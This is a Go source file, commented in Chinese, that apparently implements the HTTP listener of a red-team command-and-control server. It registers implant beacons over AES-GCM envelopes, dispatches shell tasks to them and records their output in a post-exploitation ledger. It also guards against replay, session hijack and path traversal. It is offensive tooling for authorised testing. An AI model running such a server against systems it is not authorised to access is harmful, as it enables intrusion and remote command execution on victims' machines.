// Package c2server 是 C2 listener 的 HTTP handler：checkin / heartbeat / task_poll / result。
//
// 端点走 /c2/ 前缀（不在 /api/ 下，绕过平台 JWT），用 C2 自己的认证：
//   - 所有请求体是 internal/c2 的 AES-GCM 加密信封（nonce||ciphertext）；
//   - 每个 listener 有独立 master key（settings KV），implant 端内置同一把 key；
//   - checkin：beacon 用 master key 加密、token 字段放 listener 的 pair code，
//     服务端校验 pair code 后分配 beacon_id + 随机 token（只回一次明文）；
//   - 后续消息：token 字段放分配的 token，服务端比对 SHA-256，并用 seq 防重放。
//
// 与 postex 账本对接：checkin 自动登记 postex_session，result 自动收证成 command_output 工件。
package c2server

import (
	"crypto/rand"
	"crypto/sha256"
	"crypto/subtle"
	"database/sql"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/RainClv/rapier/internal/c2"
	"github.com/RainClv/rapier/pkg/db"
)

// Server 是 C2 listener 的运行时。
type Server struct {
	db      *db.DB
	workDir string
	// pairCode：checkin 阶段的一次性配对码（按 listener_id 索引）。为空表示不校验。
	pairMu    sync.RWMutex
	pairCodes map[int64]string
}

func New(d *db.DB, workDir string) *Server {
	if workDir == "" {
		workDir = "."
	}
	return &Server{db: d, workDir: workDir, pairCodes: map[int64]string{}}
}

// SetPairCode 设置 listener 的 checkin 配对码（implant 生成时注入）。
func (s *Server) SetPairCode(listenerID int64, code string) {
	s.pairMu.Lock()
	s.pairCodes[listenerID] = code
	s.pairMu.Unlock()
}

// pairCode 读取 listener 的内存配对码。
func (s *Server) pairCode(listenerID int64) string {
	s.pairMu.RLock()
	defer s.pairMu.RUnlock()
	return s.pairCodes[listenerID]
}

// ForgetListener 删除 listener 后清掉内存中的快路径配对码。
// 不清的话，即便 DB 里的 listener 已删，拿旧配对码仍可能走 checkin 的内存快路径——
// 虽然最终会因 listener 不存在而失败，但留着一份失效密钥没有意义。
func (s *Server) ForgetListener(listenerID int64) {
	s.pairMu.Lock()
	delete(s.pairCodes, listenerID)
	s.pairMu.Unlock()
}

// Handler 返回 /c2/ 路由的 handler。
func (s *Server) Handler() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("POST /c2/checkin", s.checkin)
	mux.HandleFunc("POST /c2/beat", s.beat) // heartbeat + task_poll 合并
	mux.HandleFunc("POST /c2/result", s.result)
	return mux
}

// readEnvelope 从请求体解密信封。key 由 listener 决定（checkin 时有 listener_id 查询参数，
// 后续从 beacon_id 反查 listener）。
func (s *Server) readEnvelope(r *http.Request, listener *db.C2Listener) (c2.Envelope, []byte, error) {
	masterHex, err := s.db.ListenerMasterKey(listener.ID)
	if err != nil {
		return c2.Envelope{}, nil, err
	}
	master, err := hex.DecodeString(masterHex)
	if err != nil {
		return c2.Envelope{}, nil, err
	}
	key, err := c2.DeriveKey(master, "c2-channel")
	if err != nil {
		return c2.Envelope{}, nil, err
	}
	raw, err := io.ReadAll(io.LimitReader(r.Body, 1<<20))
	if err != nil {
		return c2.Envelope{}, nil, err
	}
	e, err := c2.Open(key, raw)
	return e, key, err
}

// reply 把响应信封加密回传。
func (s *Server) reply(w http.ResponseWriter, key []byte, typ, beaconID, token string, seq int64, payload any) {
	p, _ := json.Marshal(payload)
	e := c2.Envelope{V: 1, Type: typ, BeaconID: beaconID, Token: token, Seq: seq, Timestamp: c2.NowUnix(), Payload: p}
	blob, err := c2.Seal(key, e)
	if err != nil {
		http.Error(w, err.Error(), 500)
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(blob)
}

func hashToken(tok string) string {
	h := sha256.Sum256([]byte(tok))
	return hex.EncodeToString(h[:])
}

// authBeacon 校验 token + seq + 时间窗，返回 beacon 与派生 key。
func (s *Server) authBeacon(r *http.Request, e c2.Envelope) (*db.C2Beacon, []byte, error) {
	listener, err := s.db.GetC2ListenerByBeaconID(e.BeaconID)
	if err != nil || listener == nil {
		return nil, nil, fmt.Errorf("unknown beacon")
	}
	masterHex, err := s.db.ListenerMasterKey(listener.ID)
	if err != nil {
		return nil, nil, err
	}
	master, _ := hex.DecodeString(masterHex)
	key, _ := c2.DeriveKey(master, "c2-channel")
	b, err := s.db.GetC2Beacon(e.BeaconID)
	if err != nil || b == nil {
		return nil, nil, fmt.Errorf("beacon not registered")
	}
	if b.State == "killed" {
		return nil, nil, fmt.Errorf("beacon killed")
	}
	if subtle.ConstantTimeCompare([]byte(b.TokenHash), []byte(hashToken(e.Token))) != 1 {
		return nil, nil, fmt.Errorf("bad token")
	}
	if err := c2.ValidateSeq(b.LastSeq, e.Seq, c2.NowUnix(), e.Timestamp); err != nil {
		return nil, nil, err
	}
	return b, key, nil
}

// checkin：注册 beacon，分配 beacon_id + token（token 只回一次），并自动登记 postex session。
func (s *Server) checkin(w http.ResponseWriter, r *http.Request) {
	lidRaw := r.URL.Query().Get("listener")
	lid, _ := strconv.ParseInt(lidRaw, 10, 64)
	listener, err := s.db.GetC2Listener(lid)
	if err != nil || listener == nil || !listener.Enabled {
		http.Error(w, "unknown listener", 404)
		return
	}
	e, key, err := s.readEnvelope(r, listener)
	if err != nil {
		http.Error(w, "bad envelope: "+err.Error(), 400)
		return
	}
	if e.Type != c2.MsgCheckin {
		http.Error(w, "expected checkin", 400)
		return
	}
	var cp c2.CheckinPayload
	if err := json.Unmarshal(e.Payload, &cp); err != nil {
		http.Error(w, "bad payload", 400)
		return
	}
	// 配对码校验：内存快路径优先；服务重启后内存丢失，回退到 DB 持久化值（bugfix）。
	want := s.pairCode(lid)
	if want == "" {
		if dbCode, err := s.db.ListenerPairCode(lid); err == nil {
			want = dbCode
		}
	}
	if want != "" && subtle.ConstantTimeCompare([]byte(e.Token), []byte(want)) != 1 {
		http.Error(w, "bad pair code", 403)
		return
	}
	// 分配 beacon_id + token。beacon_id 由客户端在 checkin 里自带时只接受全新 id：
	// CreateC2Beacon 是 ON CONFLICT DO UPDATE（覆盖 token_hash、已审批的 beacon 保持
	// active），允许复用已有 id 等于任何持有配对码的人都能顶掉别的已审批 beacon、
	// 接管其会话与任务。正常 implant 的 checkin 从不带 beacon_id（见 cmd/implant），
	// 所以拒绝已存在 id 不影响正常重连。
	beaconID := strings.TrimSpace(e.BeaconID)
	if beaconID != "" {
		if !validBeaconID(beaconID) {
			http.Error(w, "invalid beacon_id", 400)
			return
		}
		if existing, gerr := s.db.GetC2Beacon(beaconID); gerr != nil {
			http.Error(w, "beacon lookup failed", 500)
			return
		} else if existing != nil {
			http.Error(w, "beacon_id already registered", 409)
			return
		}
	} else {
		beaconID = "B-" + randomHex(6)
	}
	token := randomHex(16)
	nullTask := listener.TaskID
	b, err := s.db.CreateC2Beacon(beaconID, lid, nullTask, hashToken(token),
		cp.Hostname, cp.Username, cp.Privilege, cp.OS, cp.Arch, cp.PID, cp.ExternalIP, cp.Tags)
	if err != nil {
		http.Error(w, err.Error(), 500)
		return
	}
	// 自动登记 postex 主机会话（与后渗透账本对接）。
	sessionID := b.PostexSessionID.Int64
	if sessionID == 0 && s.db != nil {
		priv := cp.Privilege
		if priv == "" {
			priv = "unknown"
		}
		exp := sql.NullTime{}
		if sess, serr := s.db.CreatePostexSession(nullTask.Int64, sql.NullInt64{}, firstNonEmpty(cp.ExternalIP, cp.Hostname),
			sql.NullInt64{}, sql.NullInt64{}, cp.Username, priv, "c2://"+beaconID, exp); serr == nil {
			sessionID = sess.ID
			_ = s.db.LinkBeaconPostexSession(beaconID, sessionID)
		}
	}
	profile := profileFromDB(listener.Profile)
	payload := map[string]any{
		"beacon_id": beaconID, "token": token, "session_id": sessionID,
		"sleep_ms": profile.SleepMs, "jitter_min_ms": profile.JitterMinMs, "jitter_max_ms": profile.JitterMaxMs,
	}
	s.reply(w, key, c2.MsgAck, beaconID, token, e.Seq+1, payload)
}

// beat：心跳 + 拉取任务。返回 pending 任务列表（领取后 state=sent）。
func (s *Server) beat(w http.ResponseWriter, r *http.Request) {
	e, _, err := readAndAuth(s, r)
	if err != nil {
		http.Error(w, err.Error(), 401)
		return
	}
	if e.Type != c2.MsgHeartbeat {
		http.Error(w, "expected heartbeat", 400)
		return
	}
	b, key, err := s.authBeacon(r, e)
	if err != nil {
		http.Error(w, err.Error(), 401)
		return
	}
	listener, _ := s.db.GetC2Listener(b.ListenerID)
	if listener == nil {
		http.Error(w, "listener not found", 404)
		return
	}
	profile := profileFromDB(listener.Profile)
	if err := s.db.TouchC2Beacon(b.BeaconID, e.Seq, profile.NextSleep()); err != nil {
		http.Error(w, err.Error(), 500)
		return
	}
	s.syncPostexCheckin(b) // 心跳回写 postex session（bugfix）

	// 待审批/已拒绝的会话可以心跳（证明载荷活着），但绝不能领到任务：
	// 否则「审批」只是一道装饰——未批准的会话照样能执行命令。
	if b.State == "pending" || b.State == "rejected" {
		s.reply(w, key, c2.MsgTask, b.BeaconID, "", e.Seq+1, map[string]any{
			"tasks": []any{}, "sleep_ms": profile.SleepMs,
			"jitter_min_ms": profile.JitterMinMs, "jitter_max_ms": profile.JitterMaxMs,
			"pending_approval": b.State == "pending",
		})
		return
	}

	tasks, err := s.db.ClaimC2Tasks(b.BeaconID, 10)
	if err != nil {
		http.Error(w, err.Error(), 500)
		return
	}
	out := make([]map[string]any, 0, len(tasks))
	for _, t := range tasks {
		out = append(out, map[string]any{
			"task_id": t.ID, "cmd": t.Cmd, "shell": t.Shell, "timeout": t.TimeoutSec,
		})
	}
	s.reply(w, key, c2.MsgTask, b.BeaconID, "", e.Seq+1, map[string]any{
		"tasks": out, "sleep_ms": profile.SleepMs,
		"jitter_min_ms": profile.JitterMinMs, "jitter_max_ms": profile.JitterMaxMs,
	})
}

// result：接收执行结果，校验 hash，落盘大输出，自动收证成 postex artifact。
func (s *Server) result(w http.ResponseWriter, r *http.Request) {
	// 先读原始字节解密（需要 listener key），再 auth。
	e, key, err := readAndAuth(s, r)
	if err != nil {
		http.Error(w, err.Error(), 401)
		return
	}
	if e.Type != c2.MsgResult {
		http.Error(w, "expected result", 400)
		return
	}
	b, _, err := s.authBeacon(r, e)
	if err != nil {
		http.Error(w, err.Error(), 401)
		return
	}
	var rp c2.ResultPayload
	if err := json.Unmarshal(e.Payload, &rp); err != nil {
		http.Error(w, "bad payload", 400)
		return
	}
	// 归属校验：任务必须属于当前 beacon，且不能是未审批/已拒绝的会话。
	// 否则一个已注册的 beacon 可以伪造 task_id 把结果写到别的任务名下、覆盖其状态。
	if b.State == "pending" || b.State == "rejected" || b.State == "killed" {
		http.Error(w, "beacon not active", 403)
		return
	}
	owner, err := s.db.C2TaskBeaconID(rp.TaskID)
	if err != nil || owner == "" || owner != b.BeaconID {
		http.Error(w, "task does not belong to beacon", 403)
		return
	}
	sum := sha256.Sum256([]byte(rp.Output))
	verified := subtle.ConstantTimeCompare([]byte(hex.EncodeToString(sum[:])), []byte(strings.ToLower(rp.OutputSha256))) == 1
	bodyFile := s.writeOutput(b.BeaconID, rp.TaskID, rp.Output)
	res, err := s.db.SaveC2Result(rp.TaskID, b.BeaconID, rp.ExitCode, rp.OutputSha256, len(rp.Output), bodyFile, rp.DurationMs, verified)
	if err != nil {
		http.Error(w, err.Error(), 500)
		return
	}
	// 推进 seq：result 也是一次有效消息，不更新则同 seq 的 result 可被重放。
	nextSleep := 5000
	if listener, _ := s.db.GetC2Listener(b.ListenerID); listener != nil {
		nextSleep = profileFromDB(listener.Profile).NextSleep()
	}
	_ = s.db.TouchC2Beacon(b.BeaconID, e.Seq, nextSleep)
	s.syncPostexCheckin(b) // 回传也算一次 check-in（bugfix）
	// 自动收证：把结果包成 postex command_output 工件，挂接 result。
	if b.PostexSessionID.Valid {
		prov, _ := json.Marshal(map[string]any{"c2_task_id": rp.TaskID, "beacon_id": b.BeaconID, "exit_code": rp.ExitCode, "hash_verified": verified})
		if a, aerr := s.db.CreatePostexArtifact(b.TaskID.Int64, b.PostexSessionID, "command_output",
			fmt.Sprintf("c2-task-%d", rp.TaskID), rp.OutputSha256, bodyFile, prov); aerr == nil {
			_ = s.db.LinkC2ResultArtifact(res.ID, a.ID)
		}
	}
	// 命令执行链：记一条 result 事件，与 dispatch 事件串在同一 beacon 链上。
	// best-effort：审计写入失败不能中断结果入库与回执。
	_ = s.db.AppendC2CommandLog(&db.C2CommandLogEvent{
		BeaconID:     b.BeaconID,
		Kind:         db.C2LogResult,
		C2TaskID:     rp.TaskID,
		ExitCode:     rp.ExitCode,
		OutputSHA256: rp.OutputSha256,
		HashVerified: verified,
	})
	s.reply(w, key, c2.MsgAck, b.BeaconID, "", e.Seq+1, map[string]any{"result_id": res.ID, "hash_verified": verified})
}

// readAndAuth 用 envelope 里的 beacon_id 反查 listener 并解密（checkin 之外的公共前处理）。
func readAndAuth(s *Server, r *http.Request) (c2.Envelope, []byte, error) {
	raw, err := io.ReadAll(io.LimitReader(r.Body, 1<<20))
	if err != nil {
		return c2.Envelope{}, nil, err
	}
	// 探明 beacon_id：先用所有 listener 的 key 尝试解密（listener 数量少，且失败快速）。
	listeners, err := s.db.ListC2Listeners()
	if err != nil {
		return c2.Envelope{}, nil, err
	}
	for _, l := range listeners {
		masterHex, err := s.db.ListenerMasterKey(l.ID)
		if err != nil {
			continue
		}
		master, _ := hex.DecodeString(masterHex)
		key, _ := c2.DeriveKey(master, "c2-channel")
		if e, err := c2.Open(key, raw); err == nil {
			return e, key, nil
		}
	}
	return c2.Envelope{}, nil, fmt.Errorf("cannot decrypt envelope")
}

// validBeaconID 约束客户端自带的 beacon_id：只允许文件名/路径安全字符，限长。
func validBeaconID(id string) bool {
	if len(id) == 0 || len(id) > 64 {
		return false
	}
	for i := 0; i < len(id); i++ {
		c := id[i]
		switch {
		case c >= 'a' && c <= 'z', c >= 'A' && c <= 'Z', c >= '0' && c <= '9', c == '-', c == '_', c == '.':
		default:
			return false
		}
	}
	return id != "." && id != ".." && !strings.Contains(id, "..")
}

// safeFileID 把 beaconID 收敛为文件名安全字符；beacon_id 来自网络信封，
// 未做约束时 "../" 可让落盘路径逃出 outputs 目录。
func safeFileID(s string) string {
	var b strings.Builder
	for _, r := range s {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '-', r == '_':
			b.WriteRune(r)
		default:
			b.WriteByte('_')
		}
	}
	out := b.String()
	if out == "" || len(out) > 64 {
		sum := sha256.Sum256([]byte(s))
		return hex.EncodeToString(sum[:12])
	}
	return out
}

func (s *Server) writeOutput(beaconID string, taskID int64, output string) string {
	dir := filepath.Join(s.workDir, "c2", "outputs")
	if err := os.MkdirAll(dir, 0700); err != nil {
		return ""
	}
	sum := sha256.Sum256([]byte(output))
	name := fmt.Sprintf("%s-%d-%s.txt", safeFileID(beaconID), taskID, hex.EncodeToString(sum[:])[:12])
	path := filepath.Join(dir, name)
	_ = os.WriteFile(path, []byte(output), 0600)
	return path
}

func profileFromDB(raw string) c2.Profile {
	var p c2.Profile
	if raw != "" {
		_ = json.Unmarshal([]byte(raw), &p)
	}
	if p.SleepMs <= 0 {
		p.SleepMs = 5000
	}
	return p
}

func randomHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func firstNonEmpty(a, b string) string {
	if a != "" {
		return a
	}
	return b
}

// syncPostexCheckin 把 beacon 的心跳时间回写到它对应的 postex 主机会话，
// 让后渗透 Tab 的"最后 check-in"与会话活性判断有效（bugfix）。
func (s *Server) syncPostexCheckin(b *db.C2Beacon) {
	if b == nil || !b.PostexSessionID.Valid || b.PostexSessionID.Int64 <= 0 {
		return
	}
	_ = s.db.TouchPostexSessionCheckin(b.PostexSessionID.Int64, time.Now())
}
